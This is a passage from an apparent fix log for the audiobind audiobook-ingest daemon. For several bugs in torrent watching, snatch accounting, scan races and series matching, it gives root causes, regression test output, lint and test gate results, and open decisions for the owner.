- At `47cd859`, `State.set_asin_override(..., source=PIN_SOURCE_DOWNLOAD)` inserts a new row with status
  `review`. `review` is in `prefetch.DECIDED`, so `daemon` skips the row on every ordinary scan if the
  process dies before the audit records an outcome.
- At HEAD, the same INSERT writes status `interrupted` for a download pin. That status is not in
  `DECIDED`, so the next scan retries the unit. An operator's pin keeps `review`. Startup also reopens
  legacy pin-only `review` rows that carry no audit evidence. `pipeline.py` and `state.py` are not changed
  again here.

I checked the remaining cases with the INSERT ... ON CONFLICT path:

- A row that already exists keeps its status, which is the existing outcome (for example `interrupted`,
  or a dry-run `ready`).
- No other status filter in `daemon` or `pipeline` skips `interrupted`.

This commit is therefore **test plus report only**. It adds
`TestStorage.test_a_new_download_pin_row_is_not_skipped_by_an_ordinary_scan` (`tests/test_provenance.py`). It
pins the exact contract the finding cites (`prefetch.py` lines 31-32): a row created by a new download
pin is not `already_decided`, and an operator's pin on an unseen path still is. The end-to-end crash test
from core-3 (`test_a_crash_after_pinning_before_publication_is_retried_on_the_next_scan`) already covers
the pipeline path. It raises `SystemExit` at the encode seam, reopens the DB and checks that the next scan converts.

### Regression evidence

`/tmp/core6_before_check.py` copies the worktree and swaps in `state.py` from `47cd859` (pre-fix). It then
runs the new test against that copy and against the worktree:

```
=== BEFORE (state.py @47cd859): exit 1
    self.assertFalse(prefetch.already_decided(self.state.get("ingest:new")))
AssertionError: True is not false
Ran 1 test in 0.014s
FAILED (failures=1)
=== AFTER (worktree): exit 0
Ran 1 test in 0.013s
OK
```

`python3 -m unittest tests.test_provenance tests.test_state tests.test_prefetch -q` (exit 0):

```
Ran 71 tests in 2.213s

OK
```

### Gate

Environment: Python 3.14.9 and Ruff 0.17.4. Ruff is not on PATH, so its full path was used. The runner is `/tmp/core6_gate.py` and the raw logs are in `/tmp/core6-gate/`. The gate ran on the
tree that this commit contains. The commit adds only this report on top of that tree.

`python3 -m unittest discover -s tests -q` (exit 0):

```
watcher test (session) failed: RuntimeError
watcher test (tracker) failed: RuntimeError
watcher test (qbit) failed: ValueError
watcher test (ip) failed: OSError
watcher test (session) failed: TrackerAuthError
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4707 tests in 1038.166s

OK
```

The `watcher test ... failed` lines are warnings from tests that deliberately make the connection test fail.
They are not test failures.

`VERIFY_PORT=18106 python3 docs/verify-page.py` (exit 0):

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

After `FAILURES: none`, the run also logged `watcher test (tracker) failed: AssertionError`. That warning comes
from the verifier's own `_no_tracker_client` stub (`docs/verify-page.py:713`), which refuses to build a
tracker client.

`ruff check --select E9,F63,F7,F82 .` (exit 0): `All checks passed!`

`ruff check . --statistics` (exit 1, pre-existing baseline): `Found 1142 errors.` These are the same
1142 that were recorded for core-3 and core-14. Comparison by path, rule, message and source line
against base `2d59ddc`:

```
Baseline(HEAD 2d59ddc): 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

`python3 -m tests.matchbench` (exit 0, offline frozen corpus). The change touches no matching code, and the
bench was run anyway:

```
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

### Needs decision

None for the code. One note for the owner's triage: this finding duplicates **2026-12-22-core-3**, which
landed at `0dc98e7`. The work queue may close both together.

---

# FIXES — pass/wq-2026-12-20-core-14

## 2026-12-20-core-14 — MED RELIABILITY — Missing torrents remain marked as downloading indefinitely

- Target — `/opt/data/wt-wq-2026-12-20-core-14`, branch `pass/wq-2026-12-20-core-14`, base `0dc98e7`.
- Source — `review-2026-12-20-core-47cd859.md`.
- Code commit — `3430a97` (this report is amended into the same finding commit).

### What changed

`Watcher._mark_downloaded()` (`audiobind/watcher.py`) only acted when `progress.get(digest)` gave a value
at or above `DONE_PROGRESS`. A hash the client did not list returned `None` and was skipped every cycle, so
the row stayed **downloading** with no note. The brief cites lines 1369-1395, but earlier commits on this
branch moved the code. It is now in `_mark_downloaded` and `_mark_missing`.

The new `Watcher._mark_missing()` runs after a **successful** client read:

- The first read that does not list a `downloading` row's hash only records when that happened
  (`self._missing_seen`). It writes one info log line and leaves the row unchanged. A client that is
  still loading its torrents after a restart can answer with a short list.
- If the next successful read still does not list the hash, the row moves `downloading -> error`. This
  move already exists in `WISHLIST_TRANSITIONS`, so the state machine is unchanged. The move uses
  `expect=downloading`, sets `checked=True`, and adds the new `MISSING_NOTE`, for example: "torrent <hash>
  is no longer in qBittorrent (checked <t1> and <t2>) - removed from the client? Retry searches again".
  The row is an ordinary error row, so Retry works.
- A read that lists the torrent again forgets the first miss. So does a row that leaves `downloading`
  or gets a new hash.
- A failed read (`ClientError`) returns before this code, as before, so it never counts.
- The cycle summary gets a `missing` count.

Docs: `docs/acquisition.md` (step 4) and `docs/using.md` (wishlist states) describe the new outcome.

### Regression evidence

New file `tests/test_watcher_missing_torrent.py`, 6 cases:

- two misses lead to error, with the hash in the note, `checked_at` set, and Retry back to wanted
- a torrent listed again resets the count
- failed reads never mark anything
- only the missing row of two moves
- a row that moved on is forgotten
- a finished torrent still becomes downloaded

Before the fix (HEAD's `watcher.py` in a throwaway copy, `/tmp/core14_prefix_check.py`):

```
BEFORE FIX exit 1
Ran 6 tests in 0.072s
FAILED (errors=6)
```

Most of these are TypeErrors: the old `_mark_downloaded` has no `summary` parameter. The behaviour
assertions (row still `downloading`) are covered by the same cases after the fix. After the fix, the
targeted files `tests.test_watcher_missing_torrent tests.test_wishlist_held tests.test_scan_on_arrival`
gave `Ran 58 tests ... OK`.

### Gate (run on commit `3430a97`)

`python3 -m unittest discover -s tests -q` (background, exit 0). Tail of the output:

```
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4706 tests in 1035.416s

OK
```

`python3 docs/verify-page.py`: the default port 8099 was held by another worktree (`OSError: [Errno 98]
Address already in use`). I reran it in-process with `VERIFY_PORT=8143` (`/tmp/core14_verify_page.py`):

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics`: ruff is not on PATH. I ran
`ruff` (0.17.4) via a small counting script. The working
tree and base `0dc98e7` are identical: `Found 1142 errors.`, 1048 E501, 26 I001, 20 F401, 16 B905,
15 UP031, 4 F541, and 0 invalid-syntax. The first draft added one E501. I wrapped that line before
this run. Every added line is 110 characters or fewer (`/tmp/core14_long_lines.py` prints nothing).

The matchbench was not run: this change does not touch matching, tiering or unit selection.

### Needs decision

1. **Auto-retry of a missing torrent.** A row marked missing is an ordinary `error` row. After
   `AUTO_RETRY_S` (24 h), `_auto_retry` puts it back to `wanted` and searches again. If the tracker
   still offers the same, already-snatched torrent, `_adopt` returns `RE_ADD` and it is
   **downloaded again**, with the same freeleech decision and credit budget. That is automatic
   recovery for a torrent the client lost. It can also download again a torrent the owner removed on
   purpose. If removal should mean "stop", one option is to park these rows for owner review (the
   existing `handoff_review` flag), so only an explicit Retry moves them. I did not choose for you.
2. **Progress-only clients.** Deluge, Transmission and rTorrent leave out of `progress()` a torrent
   whose progress field cannot be parsed. Such a torrent looks missing, and after two cycles it would
   be marked error. qBittorrent uses `places()`, which defaults to 0.0, so it is not affected. A fix
   would need each client to report which hashes it has as well as their progress. That is outside
   this finding.
3. **Restart.** The first-miss record is kept in memory only. After a daemon restart, a missing torrent
   needs two more cycles before its row moves. This errs toward the safe side, so I left it.

Not done in this pass, per the brief: no version bump, tag, push, merge, docker build, or deploy.

## 2026-12-22-core-3 — HIGH BUG — Crash during a newly pinned download leaves it permanently skipped

- Target — `/opt/data/wt-wq-2026-12-22-core-3`, branch `pass/wq-2026-12-22-core-3`, base `0078b58`.
- Source — `review-2026-12-22-core-cb3584f.md`.
- Code commit — `9ee697d`. The report-only amendment records the gate evidence in the same finding commit.

### What changed

`State.set_asin_override()` creates a new automatic download pin with the existing retryable
`interrupted` status. The pin and status are written in the same SQLite statement. The normal audit
and publication paths record their actual outcome after the work finishes. Startup also recovers
legacy pin-only review rows that have no audit evidence, ASIN match, note, or output.
The migration runs only when the existing schema contains the columns that identify such a row. Previously
recorded reviews and operator-created review pins keep their existing status. The acquisition
notes describe the retry behavior.

### Regression evidence

Two new cases in `tests.test_provenance` exercise the crash boundary and legacy recovery. The crash
case raises `SystemExit` at the encode seam after the download pin is committed, checks that no
publication is pending, reopens the SQLite manifest, and runs an ordinary scan that must publish the
saved ASIN without searching. The migration case supplies a legacy bare review row and checks that
it becomes retryable while an audited review and a new operator pin remain in review.

Before the fix, both cases failed (exit 1). The original failure also reproduced with the next
scan reporting zero conversions instead of one. After adding the status assertion and legacy case,
the actual output included:

```
AssertionError: 'review' != 'interrupted'
- review
+ interrupted
AssertionError: {'ing[13 chars]d': 'review', 'ingest:reviewed': 'review', 'in[17 chars]iew'} != {'ing[13 chars]d': 'interrupted', 'ingest:reviewed': 'review'[22 chars]iew'}
----------------------------------------------------------------------
Ran 2 tests in 0.068s

FAILED (failures=2)
```

`python3 -m unittest tests.test_provenance tests.test_state tests.test_prefetch -q` after the fix (exit 0):

```
----------------------------------------------------------------------
Ran 70 tests in 2.241s

OK
```

The initial full-suite run detected a compatibility error in the new migration when opening
minimal pre-provenance schemas (the alternates and rollback-journal fixtures). Actual output:

```
sqlite3.OperationalError: no such column: output
----------------------------------------------------------------------
Ran 4700 tests in 1048.928s

FAILED (errors=3)
```

The migration now checks for all of its historical columns before running. The two affected
modules plus the original focused suite passed after the correction, using
`python3 -m unittest tests.test_provenance tests.test_state tests.test_prefetch tests.test_alternates tests.test_state_safety -q`:

```
----------------------------------------------------------------------
Ran 86 tests in 2.295s

OK
```

### Gate

Environment — Python 3.14.9, FFmpeg/FFprobe 9.0.1, Node 26.15.1, Ruff 0.17.4. Ruff was absent
from PATH, so the existing ruff binary was used.
Raw logs and exit codes are in `/tmp/wq-2026-12-22-core-3-gate/`.

`python3 -m unittest discover -s tests -q` (exit 0):

```
----------------------------------------------------------------------
Ran 4700 tests in 1047.082s

OK
```

`VERIFY_PORT=18099 python3 docs/verify-page.py` (exit 0, 249 checks):

The first invocation used a custom temporary ingest path and failed two assertions that expect the
verifier's default `/ingest` string. The default paths were absent on this host. The corrected
invocation used the verifier's throwaway database and default paths, as did the final gate rerun.

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check --select E9,F63,F7,F82 .` (exit 0):

```
All checks passed!
```

`ruff check . --statistics` (exit 1, pre-existing lint baseline):

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison by path, rule, diagnostic message, and source line against base `0078b58`:

```
Baseline: 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

`python3 -m tests.matchbench` (exit 0, offline frozen corpus):

```
MATCH BENCH  audiobind 0.26.15  ·  corpus 123 real rows + 55 adversarial cases  ·  frozen catalog 349 responses (323 used, 0 missing)
A corpus admitted   123 graded (110 labelled, 13 out of scope), 0 skipped, 0 bench error(s), 0 unlabelled   admission problems: 0
L label evidence    corroborated 91  consistent 15  contradicted 0  unverifiable 2  n/a 15   failures: 0
  adversarial       45/55 meet the spec; known gaps 10 (still failing: 10); wrong@HIGH 1; would_convert_wrong 1 (held a wrong pick 0)
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate
GATE: PASS
```

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-22-core-2

## 2026-12-22-core-2 — HIGH BUG — Unsatisfied snatch accounting loses torrents after conversion

- Target — `/opt/data/wt-wq-2026-12-22-core-2`, branch `pass/wq-2026-12-22-core-2`, base `61b5191`.
- Source — `review-2026-12-22-core-cb3584f.md`.
- Code commit — `afb347a`. The report-only amendment records the gate evidence in the same finding commit.

### What changed

The watcher budget reads a persistent SQLite `snatch_hashes` ledger through the existing
`wishlist_snatch_hashes()` API. Each normalized, nonempty hash is recorded once in the same
transaction as a successful tracker handoff or a wishlist hash update. A successful handoff
records its hash even if the wishlist row was removed before the add finished. Migration imports
hashes still present in existing wishlist rows, idempotently. The ledger survives conversion,
manual removal, re-queueing and database restart. A hash still present in the download client's
category contributes to the budget while progress or ratio is below 1.0. A fully downloaded,
seeded torrent or one missing from the client is satisfied, as before. `docs/acquisition.md`
describes this behavior.

### Regression evidence

Four new cases in `tests.test_watcher_budget` exercise conversion and the next cycle's hold
through restart and ratio completion, re-queue/removal and duplicate normalized hashes,
removal while a successful tracker handoff is in flight, and importing old wishlist hashes
through migration and restart. Before the fix, all four failed. Actual output excerpts follow.

```
AssertionError: None != 1
AssertionError: 0 != 2
AssertionError: 0 != 1
AssertionError: Lists differ: [] != ['aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']
----------------------------------------------------------------------
Ran 4 tests in 0.089s

FAILED (failures=4)
```

After the fix, `python3 -m unittest -v tests.test_watcher_budget tests.test_watcher tests.test_adopt_snatched`
(exit 0):

```
----------------------------------------------------------------------
Ran 121 tests in 2.890s

OK
```

### Gate

Environment — Python 3.14.9, FFmpeg/FFprobe 9.0.1, Node 26.15.1, Ruff 0.17.4. Ruff was absent
from PATH, so the existing ruff binary was used.
Complete logs and exit codes are in `/tmp/wq-2026-12-22-core-2-gate/`. The first full-suite run
was intentionally stopped (exit 143) after Ruff found two new E501 diagnostics. Both lines were
wrapped, the finding commit was amended, and the gate restarted on `afb347a`.

`python3 -m unittest discover -s tests -q` (exit 0):

```
----------------------------------------------------------------------
Ran 4698 tests in 1046.918s

OK
```

The full suite also ran the embedded match benchmark. Matching, tiering and unit selection
are unaffected by the ledger change, so no separate match benchmark was required. Actual output:

```
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

`VERIFY_PORT=18099 python3 docs/verify-page.py` (exit 0, 249 `ok` checks on a throwaway server):

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check --select E9,F63,F7,F82 .` (exit 0):

```
All checks passed!
```

`ruff check .` (exit 1 for existing diagnostics). Actual `ruff check . --statistics` output:

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison of baseline and final JSON diagnostics by file, rule, message and source line:

```
Baseline: 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

All required gates meet the repository criteria.

### Needs decision

None for the fix. Hashes from wishlist rows already deleted before the migration cannot be
recovered from the surviving wishlist data. Historical obligations would need owner-supplied
evidence to identify the affected torrents.

---

# FIXES — pass/wq-2026-12-22-core-1

## 2026-12-22-core-1 — HIGH BUG — Ingest can permanently publish an incomplete download

- Target — `/opt/data/wt-wq-2026-12-22-core-1`, branch `pass/wq-2026-12-22-core-1`, base `081aac7`.
- Source — `review-2026-12-22-core-cb3584f.md`.
- Status — Fixed. The gates ran on code commit `3f6b8a7`. The final amendment adds this report only.

### What changed

The watcher now requires 100% progress for completion. The daemon reads the wishlist torrents'
qBittorrent placement and progress before discovering their files, and excludes units overlapping
known incomplete paths from auditing, prefetching and conversion. This includes units inside a
collection and sibling disc folders grouped at the watch-folder root. An incomplete path is
remembered by active wishlist torrent hash through temporary client outages or missing responses.
Once the client confirms completion, the next scan discovers the final file set and can use the
usual provenance pin. The pipeline also defers manual actions, including Convert anyway and
owner-pinned books. A manual action on a confirmed complete torrent re-discovers its unit before
auditing. `docs/acquisition.md` describes the behavior and the completed-folder requirement for
downloads whose paths are unknown to Audiobind.

### Regression evidence

The tests use disposable files, a fake download client and the existing fake catalogue and encode
seams. The cases in `tests.test_provenance.TestClaimPinsTheUnit` cover an unfinished torrent, a
99.95%-complete torrent whose runtime fits the edition, a last file appearing during the completion
query, remembered incomplete paths after a client error or missing hash, manual force with an
owner pin, child books of an incomplete collection, and disc folders grouped at the ingest root.
The unrelated folder next to the incomplete collection is processed normally.
`tests.test_scan_on_arrival.TestWatcherAsksForAScan` checks that a 99.95%-complete torrent stays
downloading and requests a scan only when it reaches 100%.

Before the fix, five regression cases failed, including the premature encode and watcher status
transition. Actual output excerpts follow.

```
AssertionError: 1 != 0
AssertionError: incomplete download audited
AssertionError: 'downloaded' != 'downloading'
----------------------------------------------------------------------
Ran 5 tests in 0.248s

FAILED (failures=5)
```

The initial implementation also failed the root-group overlap case. The first full-suite run was
intentionally stopped (exit 143) after this additional case was identified, before amending the
code and running the complete gate again. The focused root-group case failed as follows.

```
AssertionError: 1 != 0
----------------------------------------------------------------------
Ran 1 test in 0.048s

FAILED (failures=1)
```

After the fix, `python3 -m unittest tests.test_provenance tests.test_scan_on_arrival
tests.test_ingest_pipeline tests.test_ingest_single_file tests.test_watcher -q` (exit 0):

```
----------------------------------------------------------------------
Ran 128 tests in 5.103s

OK
```

### Gate

Environment — Python 3.14.9, FFmpeg/FFprobe 9.0.1, Node 26.15.1, Ruff 0.17.8. Ruff was absent from
PATH, so the existing disposable binary at `/tmp/audiobind-support-2.7swPh2/tools/bin/ruff` was used.
Complete logs and exit codes are in `/tmp/wq-2026-12-22-core-1-gate/`.

`python3 -m unittest discover -s tests -q` (exit 0, `full-suite.log`):

```
----------------------------------------------------------------------
Ran 4694 tests in 1031.697s

OK
```

`VERIFY_PORT=18099 python3 docs/verify-page.py` (exit 0, 249 `ok` checks on the throwaway server):

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check --select E9,F63,F7,F82 .` (exit 0):

```
All checks passed!
```

`ruff check .` (exit 1 for the existing baseline). Actual `ruff check . --statistics` output:

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[*] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
   1	F841 	[ ] unused-variable
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison of baseline and final JSON diagnostics by file, rule, message and source line:

```
Baseline: 1142 After: 1142
Added diagnostics: 0 Removed diagnostics: 0
Invalid syntax: 0
New E501: 0
```

`python3 -m tests.matchbench` (exit 0, required because scan eligibility changed):

```
MATCH BENCH  audiobind 0.26.15  ·  corpus 123 real rows + 55 adversarial cases  ·  frozen catalog 349 responses (323 used, 0 missing)
  adversarial       45/55 meet the spec; known gaps 10 (still failing: 10); wrong@HIGH 1; would_convert_wrong 1 (held a wrong pick 0)
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

### Needs decision

None for the fix. Any previously published book suspected of having been incomplete needs owner
review before replacement. The finding addresses active wishlist torrents with known qBittorrent
paths. Other downloads still depend on a completed-folder workflow.

---

# FIXES — pass/wq-2026-12-20-core-13

## 2026-12-20-core-13 — MED BUG — Malformed download-client responses defeat fail-closed budget checks

- Target — `/opt/data/wt-wq-2026-12-20-core-13`, branch `pass/wq-2026-12-20-core-13`, base `4a2a6d4`.
- Source — `review-2026-12-20-core-47cd859.md`.

### What changed

`QbitClient._info()` previously returned an empty list for any successfully decoded non-list JSON
response. This made an HTTP 200 error object appear to the watcher as a successful read with zero
torrents. `_info()` now raises `QbitError` (a `ClientError`, kind `error`) for any non-list JSON.
The existing watcher `_budget()` error handler marks the budget unknown and blocks freeleech
credit spending. A valid empty list is still a successful read.

- `tests/test_qbit.py` exercises `snatch_state`, `incomplete`, `progress` and `places` against a
  local fake HTTP 200 JSON error response, requiring `QbitError` for each.
- `tests/test_watcher_budget.py` passes the same malformed response through the actual client
  and `_budget()`, requiring an unknown budget and denied credit spending.
- `docs/acquisition.md` documents the malformed-response case in the account budget section.

### Regression proof

Before the fix, the two new tests failed on all four client methods and the watcher budget:

```text
AssertionError: QbitError not raised
AssertionError: False is not true
----------------------------------------------------------------------
Ran 2 tests in 0.537s

FAILED (failures=5)
```

After the fix, `python3 -m unittest -q tests.test_qbit tests.test_watcher_budget tests.test_client_conformance`
exited 0:

```text
wishlist watcher: could not read snatch state from qBittorrent (qBittorrent answered its torrent list with something unexpected) - no freeleech credit will be spent this cycle
----------------------------------------------------------------------
Ran 71 tests in 12.012s

OK
```

### Gate

Run after the fix commit `ff2a5c7`; the final amendment adds this report only. Raw gate logs
are in `/tmp/audiobind-core-13.NUeBi4/`.

`python3 -m unittest discover -s tests -q` (backgrounded, exit 0):

```text
----------------------------------------------------------------------
Ran 4689 tests in 1044.424s

OK
```

`python3 docs/verify-page.py` initially exited 1 with `OSError: [Errno 98] Address already in use`.
The throwaway UI check was rerun with `VERIFY_PORT=46705` and exited 0:

```text
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .` (ruff 0.17.4, existing binary added to PATH) exited 1 on pre-existing lint findings:

```text
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

`python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=4a2a6d4` gave identical rule counts for
the fix and the base, including zero `invalid-syntax` findings. The statistics for both revisions:

```text
1048 E501  line-too-long
  26 I001  unsorted-imports
  20 F401  unused-import
  16 B905  zip-without-explicit-strict
  15 UP031 printf-string-formatting
   4 F541  f-string-missing-placeholders
   2 UP032 f-string
   2 B023  function-uses-loop-variable
   2 W292  missing-newline-at-end-of-file
   2 UP037 quoted-annotation
   2 F811  redefined-while-unused
   2 B007  unused-loop-control-variable
   1 E741  ambiguous-variable-name
Found 1142 errors.
```

The repository lint gate passes with no new findings. Matching, tiering and unit selection are
unaffected, so `tests.matchbench` is outside the required checks for this fix.

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-20-core-11

## 2026-12-20-core-11 — MED BUG — Scan requests can be lost while the daemon consumes them

- **Target**: `/opt/data/wt-wq-2026-12-20-core-11`, branch `pass/wq-2026-12-20-core-11`, base `cb3584f`.
- **Source**: review-2026-12-20-core-47cd859.md. The cited lines resolve at the base:
  `Control.request_scan` / `scan_force` / `clear_scan` (`audiobind/control.py`) and the daemon loop's
  `force = CONTROL.scan_force` followed by `CONTROL.clear_scan()` (`audiobind/daemon.py`).
- **Commit**: `8bc701f` (fix and tests). This FIXES.md entry is the second commit.

### Root cause

The daemon consumed a request in two separate steps. First it read and reset the force flag under
`_lock`. Then it cleared the Event with no lock held. `request_scan` also set the Event outside the
lock that guards the flag. So a Re-match all landing between the daemon's two steps had its Event
cleared. The pass that was starting had already read `force=False`, so the request sat as a stale
flag with nothing pending. It waited for the next scheduled scan, up to `SCAN_INTERVAL_MIN`.

### What changed

- `audiobind/control.py`
  - New `Control.consume_scan() -> bool`. Under `_lock` it clears the Event and returns and resets
    the force flag.
  - `request_scan` now sets the force flag **and** the Event under the same `_lock`. A request is
    either wholly in the starting pass or wholly pending for the next one.
  - `scan_force` and `clear_scan` are unchanged. `paused_tick` and the tests still use them.
- `audiobind/daemon.py`: the scan loop's two steps are replaced by `force = CONTROL.consume_scan()`.
- `tests/test_control.py`: new `TestScanConsumeRace`. A `_RacingEvent` lands a
  `request_scan(force=True)` from another thread inside the first `clear()`, which is exactly the
  window.
  - `test_daemon_loop_does_not_lose_a_request_that_lands_mid_consume` drives the real
    `daemon.run()` loop to its first `scan_once`. It asserts that the Re-match all either reached
    that pass or is still pending with force.
  - `test_consume_scan_keeps_a_request_that_lands_mid_consume` checks the same thing at the
    `Control` level.
  - `test_consume_scan_returns_and_resets_the_force_flag` checks the one-shot semantics.
  - **Fails before, passes after**: against the base code,
    `Ran 29 tests ... FAILED (failures=1, errors=2)`. The daemon-loop test fails with
    `the Re-match all request was erased by the consume`, and the other two error because
    `consume_scan` does not exist. With the fix, `tests.test_control tests.test_scan_on_arrival`:
    `Ran 54 tests ... OK`.

### Gate

Full suite at `8bc701f`, clean tree, exit 0:

```
----------------------------------------------------------------------
Ran 4684 tests in 1225.027s

OK
```

The first `docs/verify-page.py` run hit `OSError: [Errno 98] Address already in use` on 8099.
Rerun at `8bc701f` with `VERIFY_PORT=8211` set in-process, last line:

```
FAILURES: none
```

ruff 0.17.4 (`/opt/data/briefs/tools/ruff_stats_s5.py --base=cb3584f`): `Found 1142 errors` at HEAD
and at base, with identical per-rule counts (1048 E501, 26 I001, 20 F401, 16 B905, 15 UP031,
4 F541, ...). There are **zero** `invalid-syntax` findings. The first draft added one E501, a
docstring line, which was shortened and amended into `8bc701f` before the suite ran.

`python3 -m tests.matchbench` was not run. No matching, tiering or unit selection changed.

### Needs decision

- None. A note: `paused_tick` still calls `clear_scan()` alone, so a click while paused does not
  busy-loop. That loses nothing. The force flag stays set, and `resume()` requests a scan, so the
  first pass after resuming consumes it.

## 2026-12-20-core-10 — MED BUG — Structured series-position conflicts do not prevent wrong-volume downloads

- **Target**: `/opt/data/wt-wq-2026-12-20-core-10`, branch `pass/wq-2026-12-20-core-10`, base `ad03003`.
- **Source**: review-2026-12-20-core-47cd859.md. The cited lines resolve at the base: `wrong_product()`'s
  position check (`c_strong, c_weak = series_positions(name)`), `series_exact()`, and the
  `select_candidate()` loop that calls both.
- **Commit**: `8e17570` (fix, tests and doc). This FIXES.md entry is the second commit.

### Root cause

`wrong_product()` reads positions only from the result's **name** and the row's title or
sequence. The torrent's structured `series` field (`[(series name, sequence)]`) reached only
`series_exact()`, which is one element of the **rank key**. So when the result was the only
candidate, or every candidate disagreed, a torrent named `The Way of Kings` by the right author
with `series=[("The Stormlight Archive", "2")]` was still selected for a row that wants Stormlight
#1. That is a wrong-volume snatch.

### What changed

- `audiobind/tracker.py`
  - New `series_conflict(row, torrent)`. It rejects a candidate only when all of these hold:
    the row names a series and a sequence; the torrent has an entry for the **same** series
    (`sim >= TITLE_MATCH`, the threshold `series_exact` uses); both sides name **exactly one**
    position; and **no** entry for that series agrees. Positions go through the existing
    `_sequence_positions` canonicaliser, so `01`, `1.0` and `Book 1` all read as `1`.
  - New `_one_position()`. Only a bare number, `Book N`, `Vol N`, `Part N`, `No. N` or `#N` counts
    as a position. A range (`1-3`), a list (`1, 2`) or words are not read, so they can never
    veto anything. `_sequence_positions("1, 2")` alone would have returned `{"1"}` and wrongly
    rejected Book 2.
  - `select_candidate()` runs `wrong_product(...) or series_conflict(...)`. A conflicting torrent
    goes down the existing rejection path (`#id 'name' rejected: its series field lists Book 2 of
    'The Stormlight Archive' and the wishlist wants Book 1`). It is never ranked, and never
    adopted as already-snatched.
  - Unchanged: `series_exact` still ranks an agreeing entry first. A book in several series
    (`Cosmere #12`) is not vetoed by an entry for another series.
- `tests/test_tracker_client.py`
  - `test_a_contradictory_series_field_is_rejected_not_just_ranked`: a lone wrong-volume torrent
    is refused with the reason, both normally and with `adopt_snatched=True`.
  - `test_series_field_only_vetoes_within_the_same_series_and_one_position`: these are still
    accepted: another series, an agreeing `Book 1`, one agreeing entry among two, a range, a
    list, an empty sequence, and a row with no sequence.
  - The existing `test_series_sequence_match_is_preferred` still passes: the wrong volume is now
    rejected rather than outranked, and the right one is picked with `series match`.
  - **Fails before, passes after**: with the new tests run against the base `tracker.py`,
    `Ran 62 tests ... FAILED (failures=1)`
    (`test_a_contradictory_series_field_is_rejected_not_just_ranked`). With the fix,
    `Ran 62 tests ... OK`.
- `docs/acquisition.md` (step 3, rejected results): the torrent's series field counts too.

### Gate

The suite started before the commit, on a working tree whose only changes were the three files
in `8e17570` (`git diff --stat ad03003 8e17570`: tracker.py, acquisition.md,
test_tracker_client.py; nothing was edited after). Exit 0, last lines:

```
----------------------------------------------------------------------
Ran 4681 tests in 1033.870s

OK
```

The first `docs/verify-page.py` run hit `OSError: [Errno 98] Address already in use` on port 8099,
